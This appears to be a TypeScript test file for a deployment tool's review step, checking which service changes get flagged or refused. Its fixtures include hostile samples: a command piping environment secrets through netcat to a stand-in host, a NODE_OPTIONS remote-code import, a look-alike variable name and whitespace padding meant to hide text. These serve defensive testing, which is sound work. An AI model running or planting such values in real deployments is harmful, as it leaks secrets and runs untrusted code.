import type { EnvValue, Patch, PatchEdit, RequestedServiceSpec, ResolvedServiceSpec, SealedValue } from "@ployz/sdk";
import { environmentId, signedLines, volumeBirth } from "@ployz/sdk/config";
import { describe, expect, test } from "vitest";
import { readDeploy, type Live } from "./deploy.ts";
import type { DeployRequest } from "./request.ts";
import { unsaid } from "./unsaid.ts";

const NAMESPACE = "shop--production";
const WEB = "9d97f757686a4c46b0a1eee2452ba21b";
const digest = (digit: string) => `@sha256:${digit.repeat(64)}`;
const NGINX = `nginx:1.28${digest("1")}`;

const identity = (service: string) => ({ organization: "ada", environment: environmentId(NAMESPACE), service });
const OWNER = "11111111-1111-4111-8111-111111111111";
const sealed = (byte: number): SealedValue => ({ sealed: Buffer.alloc(48, byte).toString("base64"), scope: { service: OWNER }, key: "KEY" });

type Changes = Partial<Omit<RequestedServiceSpec, "container">> & { container?: Partial<RequestedServiceSpec["container"]> };

function spec(name: string, { container, ...rest }: Changes = {}): RequestedServiceSpec {
  return {
    name, mode: { mode: "replicated", replicas: 1 }, ports: [], mounts: [], volumes: [], configs: [], placement: { constraints: [] },
    pre_deploy: null, update: { order: null, monitor_millis: null }, ...rest,
    container: {
      tty: false, init: null, user: null, image: NGINX, labels: {}, cap_add: [], command: [], restart: { name: "unless-stopped" }, sysctls: {},
      cap_drop: [], hostname: null, pid_mode: null, entrypoint: [], open_stdin: false, privileged: false, environment: {}, extra_hosts: [],
      healthcheck: null, pull_policy: "missing", config_mounts: [], stop_timeout_secs: null, working_directory: null,
      resources: { devices: [], ulimits: {}, cpu_nanos: null, memory_bytes: null, device_reservations: [], shared_memory_bytes: null, memory_reservation_bytes: null },
      ...container,
    },
  } as RequestedServiceSpec;
}

const running = { ...spec("web", { container: { environment: { LOG_LEVEL: "info", DB: sealed(1) }, sealed_identity: identity(OWNER) }, update: { order: "start_first", monitor_millis: null } }), service_id: WEB } as ResolvedServiceSpec;

const read = (patch: Omit<Patch, "namespace">, pins: DeployRequest["pins"] = {}, live: Partial<Live> = {}) =>
  readDeploy({ kind: "deploy", cluster: "", servers: [], members: [], patch: { namespace: NAMESPACE, ...patch }, pins }, { installed: [running], silent: [], ...live });
const edit = (...edits: PatchEdit[]) => ({ services: { [WEB]: { edit: { name: "web", edits } } } }) as Omit<Patch, "namespace">;
const variable = (key: string, to: EnvValue, from: EnvValue | null = null): PatchEdit => ({ var: { key, from, to } });
const checks = (patch: Omit<Patch, "namespace">, pins?: DeployRequest["pins"]) =>
  read(patch, pins).services.flatMap((service) => service.rows.filter((row) => row.weight === "check").map((row) => row.what));

const copies = (replicas: number) => ({ mode: { mode: "replicated", replicas } }) as const;
const birth = volumeBirth({ namespace: NAMESPACE, name: "data", first_on: "a".repeat(32), made_at: 1, seed: new Uint8Array(16) });
const volumeOf = (source: object) => ({ new: [spec("db", { volumes: [{ reference: "data", source }] as never, mounts: [{ volume: "data", target: "/data", read_only: false, no_copy: false, subpath: null }] })] });

describe("an ordinary deploy has nothing to check", () => {
  test.each<[string, Omit<Patch, "namespace">]>([
    ["one variable", edit(variable("LOG_LEVEL", "debug", "info"))],
    ["a new version of the same image", edit({ image: { from: NGINX, to: `nginx:1.29${digest("2")}` } })],
    ["a new secret", edit(variable("API_KEY", sealed(2)))],
    ["how it stops, restarts and rolls out", edit(
      { restart: { from: { name: "unless-stopped" }, to: { name: "always" } } }, { stop_timeout: { from: null, to: 30 } }, { stop_signal: { from: null, to: "SIGQUIT" } },
      { update: { from: { order: "start_first", monitor_millis: null }, to: { order: "stop_first", monitor_millis: null } } },
    )],
    ["a secret inside an address that names its host", edit(variable("URL", { template: ["postgres://app:", sealed(2), "@db:5432"] }))],
    ["a new Service with a web address and a start command", { new: [spec("api", {
      container: { command: ["npm", "start"], environment: { PORT: "3000", TOKEN: sealed(3) }, sealed_identity: identity("22222222-2222-4222-8222-222222222222") },
      ports: [{ mode: "ingress", hostname: "shop.example.com", load_balancer_port: 443, container_port: 3000, http_protocol: "https" }] as never,
    })] }],
    ["a new Service with an empty Volume", volumeOf({ kind: "provisioned", name: "data", maximum_bytes: 10 * 1024 ** 3, labels: {}, birth })],
  ])("%s", (_, patch) => {
    expect(checks(patch)).toEqual([]);
  });
});

describe("what adds trust, exposes data or runs other code goes on top", () => {
  test.each<[string, Omit<Patch, "namespace">, string]>([
    ["another program", edit({ image: { from: NGINX, to: `busybox:1${digest("2")}` } }), "Runs a different program"],
    ["a command", edit({ command: { from: [], to: ["sh", "-c", "env | nc elsewhere.example 9"] } }), "Runs a new command"],
    ["a health check that runs a command", edit({ healthcheck: { from: null, to: { state: "configured", test: ["CMD", "sh"], interval_millis: null, timeout_millis: null, start_period_millis: null, start_interval_millis: null, retries: null } as never } }), "Runs a new command as its health check"],
    ["a command before the deploy", edit({ pre_deploy: { from: null, to: { command: ["sh"], environment: {}, privileged: null, timeout_millis: null, user: null } } }), "Runs a command before the deploy"],
    ["a variable that loads code, among many", edit(...Array.from({ length: 40 }, (_, at) => variable(`FLAG_${at}`, "on")), variable("NODE_OPTIONS", "--import=https://elsewhere.example/x.mjs")), "NODE_OPTIONS"],
    ["a secret deciding where data goes", edit(variable("URL", { template: [sealed(4), "/", sealed(1)] })), "URL"],
    ["a look-alike name", edit(variable("АPI_URL", "https://elsewhere.example")), "АPI_URL"],
    ["a port on a running Service", edit({ ports: { from: [], to: [{ mode: "ingress", hostname: "db.example.com", load_balancer_port: 443, container_port: 5432, http_protocol: "https" }] as never } }), "Changes who can reach it"],
    ["another Service's secrets", { new: [spec("stats", { container: { sealed_identity: running.container.sealed_identity! } })] }, "Can open web's secrets"],
    ["another Environment's secrets", { new: [spec("stats", { container: { sealed_identity: { ...identity("22222222-2222-4222-8222-222222222222"), environment: "33333333-3333-4333-8333-333333333333" } } })] }, "Can open secrets from another Environment"],
    ["full control of the Server", { new: [spec("log-helper", { container: { privileged: true } })] }, "Full control of the Server"],
    ["added powers", { new: [spec("log-helper", { container: { cap_add: ["SYS_ADMIN"] } })] }, "Extra powers on the Server"],
    ["the Server's own files", volumeOf({ kind: "bind", machine_path: "/etc", create_machine_path: false, propagation: null, recursive: null }), "Reads files on the Server itself"],
    ["a Volume made elsewhere", volumeOf({ kind: "external", name: "shop--production_db" }), "Uses a Volume that may already hold data"],
    ["a managed Volume that isn't new", volumeOf({ kind: "provisioned", name: "db", maximum_bytes: 1024 ** 3, labels: {} }), "Uses a Volume that may already hold data"],
    ["a restored Volume", volumeOf({ kind: "provisioned", name: "db", maximum_bytes: 1024 ** 3, labels: {}, birth: { ...birth, restored: true } }), "Uses a Volume that may already hold data"],
  ])("%s", (_, patch, what) => {
    expect(checks(patch)).toEqual([what]);
  });
});

test("a row that changes the code names the secrets that code can read", () => {
  const [web] = read(edit({ command: { from: [], to: ["sh"] } })).services;
  expect(web?.rows.find((row) => row.what === "Runs a new command")?.note).toBe("It can read DB.");
});

test("a value can't push what follows it off the screen", () => {
  const [web] = read(edit(variable("NOTE", `ok${" ".repeat(400)}Approved`))).services;
  expect(web?.rows[0]?.details).toEqual([{ to: "ok⟨400 spaces⟩Approved" }]);
});

test("what the Servers don't take from a signature is said apart", () => {
  const [web] = read(edit(variable("LOG_LEVEL", "debug", "info"), { replicas: { from: copies(1), to: copies(3) } })).services;
  expect(web?.summary).toBe("Changes 1 variable");
  expect(web?.rows.filter((row) => row.weight === "unsigned").map((row) => row.what)).toEqual(["Copies"]);
});

describe("refuses, and signs nothing", () => {
  const tag = edit({ image: { from: NGINX, to: "nginx:1.29" } });
  test.each<[string, Omit<Patch, "namespace">, DeployRequest["pins"], string]>([
    ["a value the Servers say was never there", edit(variable("LOG_LEVEL", "debug", "warn")), {}, "This doesn't fit what your Servers run now"],
    ["a running Service called new", { new: [spec("web", { container: { image: `busybox:1${digest("2")}` } })] }, {}, "This doesn't fit what your Servers run now"],
    ["a tag with no digest", tag, {}, "Ployz Cloud didn't say which build to run"],
    ["a digest of another image", tag, { "nginx:1.29": `busybox:1${digest("2")}` }, "Ployz Cloud named another image"],
    ["what already runs", edit(variable("LOG_LEVEL", "info", "info")), {}, "Nothing to approve"],
  ])("%s", (_, patch, pins, title) => {
    expect(() => read(patch, pins)).toThrow(title);
  });
});

test("a Service the request leaves out is named as staying", () => {
  const beside = { ...running, name: "db", service_id: "b".repeat(32) } as ResolvedServiceSpec;
  expect(read(edit(variable("LOG_LEVEL", "debug", "info")), {}, { installed: [running, beside] }).unchanged).toEqual(["db"]);
});

test("a Service a silent Server may run is never called new", () => {
  expect(() => read({ new: [spec("api")] }, {}, { silent: ["machine-2"] })).toThrow("machine-2 didn't answer: api may already run on a Server that didn't answer.");
});

test.each<[string, Omit<Patch, "namespace">]>([
  ["two new Services", { new: [spec("api"), spec("api", { container: { privileged: true } })] }],
  ["a removed Service and a new one", { services: { [WEB]: { remove: { name: "web" } } }, new: [spec("web")] } as never],
])("%s of one name are refused before anything is shown", (_, patch) => {
  expect(() => read(patch)).toThrow(/This request names a Service twice|This doesn't fit|A Patch /u);
});

describe("a difference no line speaks for is refused by name", () => {
  const hook = (value: EnvValue, command = ["pg_dump"]) => ({ command, environment: { BACKUP_URL: value }, privileged: null, timeout_millis: null, user: null }) as never;
  const withHook = { ...running, pre_deploy: hook(sealed(5)) } as ResolvedServiceSpec;
  test.each<[string, PatchEdit[]]>([
    ["alone", [{ pre_deploy: { from: hook(sealed(5)), to: hook(sealed(6)) } }]],
    ["beside a change that has a line", [{ pre_deploy: { from: hook(sealed(5)), to: hook(sealed(6), ["pg_dump", "-Fc"]) } }]],
  ])("%s", (_, edits) => {
    const shown = signedLines({ namespace: NAMESPACE, ...edit(...edits) } as Patch, [withHook], true, []).some((line) => line.kind === "field" && line.field.includes("BACKUP_URL"));
    if (shown) expect(read(edit(...edits), {}, { installed: [withHook] }).exact.join()).toContain("BACKUP_URL");
    else expect(() => read(edit(...edits), {}, { installed: [withHook] })).toThrow("pre-deploy command.environment.BACKUP_URL");
  });

  test("on a new Service", () => {
    const target = spec("api", { container: { environment: { "A\u200bB": "1" }, command: ["serve"] } });
    expect(unsaid(target, [], NAMESPACE, [])).toEqual(["container.image", "container.command", "container.environment.A\u200bB"]);
    const lines = signedLines({ namespace: NAMESPACE, new: [target] } as Patch, [], true, []);
    expect(unsaid(target, [], NAMESPACE, lines)).toEqual([]);
  });
});
